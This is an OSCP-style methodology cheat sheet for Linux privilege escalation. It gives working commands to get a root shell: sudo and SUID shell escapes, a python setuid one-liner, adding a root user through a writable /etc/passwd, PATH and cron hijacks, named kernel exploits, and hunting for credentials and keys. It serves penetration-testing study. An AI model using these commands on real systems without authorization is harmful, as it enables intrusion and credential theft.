# OSCP methodology — Linux privilege escalation

## Automated first pass
- `linpeas.sh` (run and read the RED/YELLOW), `pspy` (watch cron/processes without root), `linenum.sh`.

## Manual checklist (highest ROI first)
- `sudo -l` — any NOPASSWD / allowed binary -> check GTFOBins (`sudo /usr/bin/find . -exec /bin/sh \;`, `sudo vim -c ':!/bin/sh'`, `sudo less`, `sudo awk`, `sudo env`, `LD_PRELOAD`/`LD_LIBRARY_PATH` if `env_keep`).
- SUID/SGID: `find / -perm -4000 -type f 2>/dev/null` -> check each on GTFOBins (`find`, `nmap --interactive`, `cp`, `bash -p`, custom SUID binaries -> strings/ltrace for a relative-path command you can hijack via `$PATH`).
- Capabilities: `getcap -r / 2>/dev/null` (`cap_setuid` on python/perl -> `python -c 'import os;os.setuid(0);os.system("/bin/bash")'`).
- Cron: `cat /etc/crontab`, `/etc/cron.*`, world-writable scripts run by root, wildcard injection (`tar *`), PATH hijack in a root cron.
- Writable files: `/etc/passwd` (add a root user with a known hash), `/etc/shadow`, writable service unit / init script, writable `.ssh/authorized_keys`.
- Kernel: `uname -r` -> `searchsploit linux kernel <ver>` (DirtyCow/DirtyPipe/pwnkit `CVE-2021-4034`/OverlayFS) — last resort, can crash the box.
- Creds: `.bash_history`, config files, `db creds`, private keys, password reuse, `mysql`/service creds, `/var/backups`.
- Docker/LXC group, NFS `no_root_squash`, `cap_dac_read_search`.

## Proof
- `id` shows `uid=0(root)`; grab `/root/proof.txt` / the root flag.
